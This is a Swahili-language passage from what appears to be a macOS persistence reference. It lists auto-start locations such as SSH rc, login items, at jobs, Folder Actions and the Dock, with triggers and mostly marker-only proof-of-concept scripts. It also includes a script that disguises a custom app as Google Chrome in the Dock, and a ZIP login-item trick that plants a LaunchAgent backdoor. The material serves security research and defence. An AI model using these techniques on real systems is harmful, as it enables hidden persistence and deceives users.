- **Utambulisho wa utekelezaji:** Akaunti ya mtumiaji wa Vim.

PoC ifuatayo iliyotengwa iliendeshwa kwa `/usr/bin/vim` ya macOS; haiandiki mapendeleo halisi ya Vim wala hati zilizo wazi:

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim ina njia tofauti ya usanidi wa mtumiaji, `$XDG_CONFIG_HOME/nvim/init.lua` au `init.vim`, na pia hupakia hati zilizo katika saraka zake za muda wa uendeshaji za `plugin/` kulingana na [nyaraka za uanzishaji](https://neovim.io/doc/user/starting/). Neovim haikuwa imesakinishwa kwenye mashine ya majaribio ya macOS 26.5.2, kwa hiyo lahaja hii haikuendeshwa hapo.

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>Amri za usanidi wa kiteja cha SSH

- **Lengo la kuandikia:** `~/.ssh/config`, au faili nyingine ambayo tayari imejumuishwa humo. Hii ni faili ya usanidi wa **kiteja** ; ni tofauti na faili ya upande wa seva ya `~/.ssh/rc` iliyoelezwa hapa chini.
- **Kichochezi:** Utekelezaji unaolingana wa `ssh`. `Match exec` huendesha amri ya ndani wakati kiteja kinatathmini usanidi wake, hata kwa `ssh -G`, ambayo huchapisha usanidi bila kuunganisha. `ProxyCommand` huendeshwa kiteja kinapoanzisha muunganisho unaolingana. `LocalCommand` huendeshwa tu baada ya muunganisho kufanikiwa na inahitaji `PermitLocalCommand yes` (chaguo-msingi ni `no`). Hivi vina muda na masharti ya awali tofauti; kuandika faili pekee hakuvitekelezi. Tazama [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5) ya mradi asilia.
- **Utambulisho wa utekelezaji:** Mtumiaji wa ndani anayeendesha `ssh`. Lazima kuwe na seva pangishi inayolingana, faili ya usanidi inayotumika na muunganisho wowote unaohitajika. `ssh -F` inaweza kuchagua faili tofauti ya usanidi.

PoC hii ya alama pekee iliendeshwa kwa kiteja cha SSH cha Apple kwenye macOS 26.5.2. `-G` hujaribu `Match exec` bila kuanzisha muunganisho wa mtandao au kusoma usanidi halisi wa SSH wa mtumiaji:

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>Faili za uanzishaji wa kitatuzi

- **Lengo la kuandika:** `~/.lldbinit` au faili maalum ya programu yenye kipaumbele cha juu zaidi, kama vile `~/.lldbinit-lldb`. LLDB husoma moja wakati wa kuwasha kitatuzi. Faili ya `.lldbinit` katika saraka ya sasa **hait** ekelezwi kwa chaguomsingi; mtumiaji lazima awashe `target.load-cwd-lldbinit` au atumie `--local-lldbinit`. Tazama [mwongozo wa LLDB](https://lldb.llvm.org/man/lldb.html).
- **Kichochezi na utambulisho:** Mtumiaji huanzisha LLDB bila `--no-lldbinit`; amri hutekelezwa kama mtumiaji huyo. Kufungua tu mradi hakumaanishi kwamba `.lldbinit` ya mradi itatekelezwa.

Jaribio lifuatalo la alama pekee lilitekelezwa dhidi ya LLDB kwenye macOS 26.5.2, kwa kutumia saraka za nyumbani na za kufanya kazi zilizotengwa:

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

Kwa **GDB**, [hati za uanzishaji za mradi wa awali](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) zinaorodhesha `$HOME/Library/Preferences/gdb/gdbinit` na kisha `~/.gdbinit` kwenye macOS. Faili ya `.gdbinit` katika saraka ya sasa hudhibitiwa na [njia salama ya upakiaji otomatiki](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), na `-nx`/`-nh` huzuia faili za uanzishaji. GDB haikuwa imesakinishwa kwenye Mac ya majaribio, kwa hiyo toleo hili halikujaribiwa kwenye kompyuta hiyo.

### SSHRC

Maelezo: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Inafaa kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini SSH inahitaji kuwashwa na kutumiwa
- Kukwepa TCC: [✅](https://emojipedia.org/check-mark-button)
  - Matumizi ya SSH ili kupata ufikiaji wa FDA

#### <span class="translation-source-anchor" id="location-12"></span>Mahali

- **`~/.ssh/rc`**
  - **Kichochezi**: Kuingia kupitia SSH
- **`/etc/ssh/sshrc`**
  - Huhitaji ruhusa ya root
  - **Kichochezi**: Kuingia kupitia SSH

> [!CAUTION]
> Ili kuwasha SSH, Ufikiaji Kamili wa Diski unahitajika:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>Maelezo na Unyonyaji

Kwa chaguomsingi, isipokuwa `PermitUserRC no` iwekwe kwenye `/etc/ssh/sshd_config`, mtumiaji **anapoingia kupitia SSH** , hati za **`/etc/ssh/sshrc`** na **`~/.ssh/rc`** hutekelezwa.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**Vipengee vya Kuingia**

Maelezo: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Muhimu kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini unahitaji kutekeleza `osascript` kwa kutumia hoja
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>Maeneo

- **Programu saidizi ya kipengee cha kuingia iliyosajiliwa:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (eneo la kawaida lililojumuishwa kwenye kifurushi).
  - **Kichocheo:** Usajili unaweza kuanzisha programu saidizi mara moja; kisha huanza kwenye miingio ya baadaye ya mtumiaji, kutegemea idhini.
- **Wakala/daemon iliyojumuishwa na kusajiliwa:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` au `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Kichocheo:** Wakala aliyeidhinishwa anaweza kuanza wakati wa usajili na kwenye miingio ya baadaye; daemon aliyeidhinishwa huanza wakati wa kuwasha mfumo. Daemon anahitaji idhini ya msimamizi.

#### <span class="translation-source-anchor" id="description-3"></span>Maelezo

Katika **Mipangilio ya Mfumo → Jumla → Vipengee vya Kuingia na Viendelezi**, watumiaji wanaweza kukagua vipengee vya kuingia na vya chinichini. macOS 13 na matoleo ya baadaye hutoa [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) kwa ajili ya kusajili vipengee vya kuingia, mawakala wa uzinduzi na daemons za uzinduzi zilizojumuishwa kwenye kifurushi. [Tabia ya `register()`](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) hutofautiana kulingana na aina na hali ya idhini. **Kuweka programu saidizi ndani ya kifurushi cha programu hakutoshi kusajili kipengee kipya cha kuingia.** Kinyume chake, ikiwa kitekelezi cha programu saidizi iliyosajiliwa tayari kinaweza kuandikwa, kukibadilisha kunaweza kuathiri uzinduzi wake unaofuata bila usajili mpya; hakikisha kwanza njia halisi na ukaguzi wa sahihi ya msimbo.

Ifuatayo ni njia ya kusoma tu ya kutafuta programu saidizi zilizojumuishwa kwenye kifurushi kwenye Mac; haisajili wala kuanzisha yoyote kati yake:

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

Kwa plist ya uzinduzi iliyojumuishwa kwenye kifurushi, tafuta `BundleProgram` **ikilinganishwa na mzizi wa kifurushi cha programu** (kwa mfano `Contents/MacOS/Helper`), kama [mwongozo wa Apple wa uhamishaji wa Service Management](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos) unavyoeleza. Orodha ya `/Applications` ya kusoma tu kwenye Mac ya utafiti ilipata maingizo 14 ya programu saidizi zilizojumuishwa kwenye vifurushi na matamko matano ya `BundleProgram`; njia zote tano zilitatuliwa, na mbili zilifaulu ukaguzi wa uwezo wa mtumiaji kuziandika. Ukaguzi huo **hauthibitishi** kwamba mojawapo ya programu saidizi hizo imesajiliwa, imewezeshwa, inaweza kutekelezwa baada ya uthibitishaji wa sahihi, au inaweza kufikiwa na sandbox. `sfltool dumpbtm` iliorodhesha rekodi 150 zenye majina kwenye Mac hii; ni zana ya ukaguzi, si kipimo cha kuthibitisha kuwa kila rekodi inaendeshwa.

Vipengee vya zamani vya kuingia vinaweza pia kudhibitiwa kupitia matukio ya Apple. Inawezekana kuorodhesha, kuongeza na kuondoa vipengee hivyo kutoka kwenye mstari wa amri, ingawa kuviongeza hubadilisha usanidi endelevu wa kuingia wa mtumiaji na huenda kukahitaji idhini ya Automation:<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` ni maelezo ya utekelezaji, si eneo linaloungwa mkono la kusakinisha payload kwa kuandika faili tu. API ya zamani ya `SMLoginItemSetEnabled` imebadilishwa na `SMAppService` kwa programu saidizi mpya; njia ya `/var/db/com.apple.xpc.launchd/loginitems.501.plist` iliyotajwa awali kwenye ukurasa haikuwepo kwenye mashine ya majaribio ya macOS 26.5.2. Tumia API ya usajili na hali ya kiolesura cha mfumo unapokagua vipengee vya kisasa vya kuingia, badala ya kudhani njia ya hifadhidata.

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ZIP kama Kipengee cha Kuingia

(Angalia sehemu iliyotangulia kuhusu Vipengee vya Kuingia; hii ni nyongeza)

Ikiwa utahifadhi faili la **ZIP** kama **Kipengee cha Kuingia** , **`Archive Utility`** italifungua, na ikiwa faili la zip lilihifadhiwa, kwa mfano, katika **`~/Library`** na lilikuwa na Folda ya **`LaunchAgents/file.plist`** yenye mlango wa nyuma, folda hiyo itaundwa (haipo kwa chaguomsingi) na plist itaongezwa, ili mtumiaji atakapoingia tena wakati ujao, **mlango wa nyuma ulioonyeshwa kwenye plist utekelezwe**.

Chaguo jingine litakuwa kuunda faili za **`.bash_profile`** na **`.zshenv`** ndani ya saraka HOME ya mtumiaji, ili mbinu hii ifanye kazi hata kama folda ya LaunchAgents tayari ipo.

### <span class="translation-source-anchor" id="at"></span>Katika

Maelezo ya kiufundi: [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Inafaa kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini unahitaji **kutekeleza** **`at`** na lazima iwe **imewezeshwa**
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>Mahali

- Unahitaji **kutekeleza** **`at`** na lazima iwe **imewezeshwa**

#### <span class="translation-source-anchor" id="description-4"></span>**Maelezo**

Kazi za `at` zimeundwa kwa ajili ya **kuratibu kazi za mara moja** zitakazotekelezwa kwa wakati maalum. Tofauti na kazi za cron, kazi za `at` huondolewa kiotomatiki baada ya kutekelezwa. Ni muhimu kutambua kwamba kazi hizi hudumu hata baada ya mfumo kuwashwa upya, jambo linalozifanya kuwa hatari za usalama zinazoweza kutokea katika hali fulani.<sup>[[16]](#references)</sup>

Faili iliyojumuishwa ya `com.apple.atrun.plist` ina `Disabled = true`, lakini launchd huhifadhi kando mipangilio inayotumika ya kuwezesha/kuzima. Kwenye mashine ya majaribio ya macOS 26.5.2, `launchctl print-disabled system` iliripoti kuwa `com.apple.atrun` **imewezeshwa** , licha ya ufunguo huo uliowekwa kwenye faili iliyojumuishwa. Kagua hali inayotumika kabla ya kudai kuwa kazi za `at` zitatekelezwa:

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

Msimamizi anaweza kuwezesha huduma ya `atrun` iliyozimwa kwa kutumia `launchctl`; mfano ufuatao wa kihistoria hubadilisha hali ya huduma ya mfumo na **hauku** endeshwa kwenye Mac ya utafiti:

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Hii itaunda faili baada ya saa 1:

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Kagua foleni ya kazi ukitumia `atq:`

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

Hapo juu tunaweza kuona kazi mbili zilizopangiwa. Tunaweza kuchapisha maelezo ya kazi kwa kutumia `at -c JOBNUMBER`

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> Ikiwa kazi za AT hazijawezeshwa, kazi zilizoundwa hazitatekelezwa.

**Faili za kazi** zinaweza kupatikana katika `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

Jina la faili lina foleni, nambari ya kazi na muda uliopangwa wa kutekelezwa kwake. Kwa mfano, tuangalie `a0001a019bdcd2`.

- `a` - hili ndilo foleni
- `0001a` - nambari ya kazi katika mfumo wa heksadesimali, `0x1a = 26`
- `019bdcd2` - muda katika mfumo wa heksadesimali. Unawakilisha idadi ya dakika zilizopita tangu mwanzo wa enzi. `0x019bdcd2` ni `26991826` katika mfumo wa desimali. Tukizidisha kwa 60 tunapata `1619509560`, ambayo ni `GMT: 2021. April 27., Tuesday 7:46:00`.

Tukichapisha faili ya kazi, tunaona kuwa ina taarifa zilezile tulizopata kwa kutumia `at -c`.

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Arifa za Kalenda za kufungua faili

- **Lengo la kuandikia:** Kifurushi cha programu kinachoweza kutekelezwa au faili nyingine ambayo **tayari imechaguliwa** na arifa maalum ya **Fungua faili** ya tukio la Kalenda. Kuunda au kuhariri arifa yenyewe kunahitaji ufikiaji wa tukio hilo la kalenda kupitia Kalenda au chanzo cha data ya kalenda kilichoidhinishwa; kuandika faili ya nasibu hakuundi arifa.
- **Kichochezi:** Muda uliopangwa wa arifa kwenye Mac ambapo Kalenda huchakata tukio. Tukio linalojirudia linaweza kurudia kitendo hicho. [Mwongozo wa sasa wa Kalenda wa Apple](https://support.apple.com/guide/calendar/icl1012/mac) unathibitisha chaguo la arifa ya **Maalum → Fungua faili** kwenye macOS 26.
- **Utambulisho wa utekelezaji na vizuizi:** Kalenda hufungua faili iliyochaguliwa kwa mtumiaji aliyeingia kupitia programu inayohusishwa nayo. Kuzindua kifurushi cha programu kunaweza kutekeleza msimbo wake kama mtumiaji huyo, kulingana na Gatekeeper, karantini na ukaguzi mwingine wa macOS. Faili ya kawaida ya hati inaweza kufunguliwa tu kwenye kihariri; kiendelezi chake pekee hakithibitishi kuwa msimbo unatekelezwa.

Ili kutathmini faili inayoweza kutumika kwa usalama, kagua arifa ya tukio kwenye Kalenda na ruhusa za faili iliyochaguliwa. Njia hii imeelezwa kwa kutegemea mwongozo wa Apple na **haikujaribiwa** kwenye Mac ya utafiti, kwa sababu kuijaribu kungebadilisha kalenda inayotumika na kusubiri tukio la kompyuta ya mezani. Jaribio kwenye akaunti ya muda linaweza kuchagua kifurushi cha programu chenye alama pekee, kuweka arifa ya Fungua faili ya muda wa karibu ujao, kuthibitisha uzinduzi, kisha kufuta tukio na programu.

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>Uendeshaji otomatiki wa Shortcuts kwenye macOS

- **Malengo ya kuandikia:** Faili inayoweza kutekelezwa ambayo **tayari imerejelewa** na kitendo cha njia ya mkato, au njia ya mkato iliyopo ambayo mtumiaji aliyeidhinishwa anaweza kuhariri. Faili ya nasibu ya `.shortcut` au kuandika kwenye hifadhidata ya Shortcuts isiyoandikwa katika nyaraka si njia inayoungwa mkono ya kusajili uendeshaji otomatiki.
- **Kichochezi na utambulisho:** Tukio la uendeshaji otomatiki lililowekwa awali na kuwashwa, kama vile muda wa siku au tukio la programu, huendesha njia ya mkato kwa mtumiaji aliyeingia. [Mwongozo wa sasa wa uendeshaji otomatiki wa Mac wa Apple](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) unaorodhesha matukio yanayotumika, unaeleza wakati uendeshaji otomatiki unaweza kufanyika bila kuuliza, na unaeleza jinsi ya kuondoa kichochezi. [Mwongozo wa faragha wa Shortcuts wa Apple](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) unahitaji **Allow Running Scripts** kwa vitendo vya hati, na vitendo mahususi bado vinaweza kuomba ruhusa.

Hii ni njia ya masharti ya kuandika-kisha-kutekeleza **ikiwa tu kitendo kilichopo kinapakia lengo linaloweza kuandikiwa**. Kuunda uendeshaji otomatiki mpya kupitia kiolesura hubadilisha mipangilio inayotumika na hakukujaribiwa kwenye Mac ya utafiti. Katika akaunti ya muda, mmiliki anaweza kusanidi njia ya mkato ya muda wa siku ambayo hati yake inaandika alama kwenye `/tmp/ht-shortcuts-marker`, kuwezesha ruhusa zinazohitajika, kuthibitisha alama baada ya tukio, kisha kufuta uendeshaji otomatiki, njia ya mkato na alama.

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Vitendo vya Automator na Vitendo vya Haraka

- **Malengo ya kuandikia:** `~/Library/Automator/*.action` (mtumiaji) na `/Library/Automator/*.action` (msimamizi) kwa vifurushi vya vitendo. Mtiririko wa kazi wa Quick Action uliohifadhiwa kwa kawaida huwekwa kwenye `~/Library/Services/*.workflow`; hakikisha njia halisi ya mtiririko wa kazi iliyochaguliwa na mtumiaji. [Marejeleo ya mfumo wa Automator ya Apple](https://developer.apple.com/documentation/automator) yanaorodhesha saraka za kutafuta vitendo.
- **Kichochezi:** Automator hupakia vifurushi vya vitendo vinavyopatikana inapofanya kazi, lakini kazi ya kitendo huendeshwa wakati mtiririko wa kazi unaokitumia unapotekelezwa. Kitendo cha Haraka huendeshwa mtumiaji anapokichagua kutoka Finder, Huduma, au menyu nyingine iliyoonyeshwa. Mtiririko wa kazi wa Kitendo cha Folda huendeshwa vitu vinapoongezwa kwenye folda yake **ambayo tayari imeunganishwa** , na mtiririko wa kazi wa Kengele ya Kalenda huendeshwa wakati wa tukio lake. [Aina za mtiririko wa kazi za Apple](https://support.apple.com/guide/automator/aut7cac58839/mac) hutofautisha matukio haya. Kuandika tu kitendo au mtiririko wa kazi hakuunganishi folda wala kuratibu tukio la kalenda.
- **Utambulisho wa utekelezaji na masharti:** Akaunti inayoendesha mtiririko wa kazi; Automator au programu inayoianzisha lazima ipakie kitendo, na ukaguzi wowote wa sasa wa kutia sahihi msimbo au wa faragha lazima uruhusu kitendo hicho. Kifurushi cha kitendo kinachoweza kuandikwa ambacho tayari kimerejelewa na mtiririko wa kazi unaotumika ni hali tofauti na kusakinisha kitendo kipya na kusubiri kichaguliwe.

Saraka za mtumiaji za `Automator` na `Services` zilikuwepo kwenye Mac ya majaribio ya macOS 26.5.2; `/Library/Automator` haikuwepo. Hakuna mtiririko wa kazi unaotumika ulioundwa, kuunganishwa, au kutekelezwa. Tumia akaunti ya majaribio na kitendo/mtiririko wa kazi unaoweka alama pekee ili kuthibitisha njia mahususi ya upakiaji. Sehemu tofauti ya [Vitendo vya Folda](#folder-actions) inaeleza kwa kina zaidi chanzo hicho cha tukio.

### <span class="translation-source-anchor" id="folder-actions"></span>Vitendo vya Folda

Maelezo: [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Maelezo: [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Ni muhimu kwa kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini unahitaji kuweza kuita `osascript` pamoja na hoja ili kuwasiliana na **`System Events`** na kuweza kusanidi Vitendo vya Folda
- Kukwepa TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Ina baadhi ya ruhusa za msingi za TCC kama vile Eneo-kazi, Hati na Vipakuliwa

#### <span class="translation-source-anchor" id="location-14"></span>Mahali

- **`/Library/Scripts/Folder Action Scripts`**
  - Inahitaji root
  - **Kichochezi**: Ufikiaji wa folda iliyobainishwa
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Kichochezi**: Ufikiaji wa folda iliyobainishwa

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>Maelezo na Unyonyaji

Vitendo vya Folda ni hati zinazochochewa kiotomatiki na mabadiliko katika folda, kama vile kuongeza au kuondoa vitu, au vitendo vingine kama kufungua au kubadilisha ukubwa wa dirisha la folda. Vitendo hivi vinaweza kutumika kwa kazi mbalimbali, na vinaweza kuchochewa kwa njia tofauti, kama vile kutumia kiolesura cha Finder au amri za terminal.<sup>[[17]](#references)[[18]](#references)</sup>

Ili kusanidi Vitendo vya Folda, unaweza kuchagua mojawapo ya njia hizi:

1. Kuunda mtiririko wa kazi wa Folder Action kwa kutumia [Automator](https://support.apple.com/guide/automator/welcome/mac) na kuusakinisha kama huduma.
2. Kuambatisha hati mwenyewe kupitia Folder Actions Setup katika menyu ya muktadha wa folda.
3. Kutumia OSAScript kutuma ujumbe wa Apple Event kwa `System Events.app` ili kusanidi Folder Action kiotomatiki.
   - Mbinu hii ni muhimu hasa kwa kupachika kitendo kwenye mfumo, na kutoa kiwango fulani cha udumifu.

Hati ifuatayo ni mfano wa kile kinachoweza kutekelezwa na Folder Action:

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Ili kufanya hati iliyo hapo juu itumike na Folder Actions, ikusanye kwa kutumia:

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Baada ya hati kukusanywa, sanidi Folder Actions kwa kutekeleza hati iliyo hapa chini. Hati hii itawasha Folder Actions kwa jumla na kuambatisha hati iliyokusanywa awali kwenye folda ya Desktop.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Tekeleza hati ya usanidi kwa kutumia:

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- Hivi ndivyo unavyoweza kutekeleza udumifu huu kupitia GUI:

Hii ndiyo hati itakayotekelezwa:

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Ikusanye kwa kutumia: `osacompile -l JavaScript -o folder.scpt source.js`

Ihamishie kwenye:

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Kisha, fungua programu ya `Folder Actions Setup`, chagua **folda unayotaka kufuatilia** na uchague **`folder.scpt`** kwa upande wako (kwangu niliipa jina output2.scp):

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

Sasa, ukifungua folda hiyo kwa kutumia **Finder**, hati yako itatekelezwa.

Usanidi huu ulihifadhiwa katika **plist** iliyo katika **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** katika umbizo la base64.

Sasa, tujaribu kuandaa udumifu huu bila ufikiaji wa GUI:

1. **Nakili `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** hadi `/tmp` ili kuihifadhi kama nakala rudufu:
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Ondoa** Folder Actions ulizoweka hivi punde:

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Sasa kwa kuwa tuna mazingira tupu

3. Nakili faili ya nakala rudufu: `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Fungua Folder Actions Setup.app ili kutumia usanidi huu: `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> Na hili halikunifanyia kazi, lakini hayo ndiyo maelekezo kutoka kwenye maelezo ya utekelezaji:(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Njia za mkato za Dock

Maelezo ya utekelezaji: [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Ni muhimu kwa ajili ya kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Lakini unahitaji kuwa umesakinisha programu hasidi ndani ya mfumo
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>Mahali

- `~/Library/Preferences/com.apple.dock.plist`
  - **Kichochezi**: Mtumiaji anapobofya programu iliyo ndani ya kituo cha programu

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>Maelezo na Unyonyaji

Programu zote zinazoonekana kwenye Kituo cha Programu zimebainishwa ndani ya plist: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

Inawezekana **kuongeza programu** kwa kutumia tu:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

Kwa kutumia **ujanja wa kijamii** unaweza **kujifanya, kwa mfano, Google Chrome** ndani ya Kituo cha Programu na kwa hakika kutekeleza hati yako mwenyewe:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>Mbinu za Kuingiza Maandishi

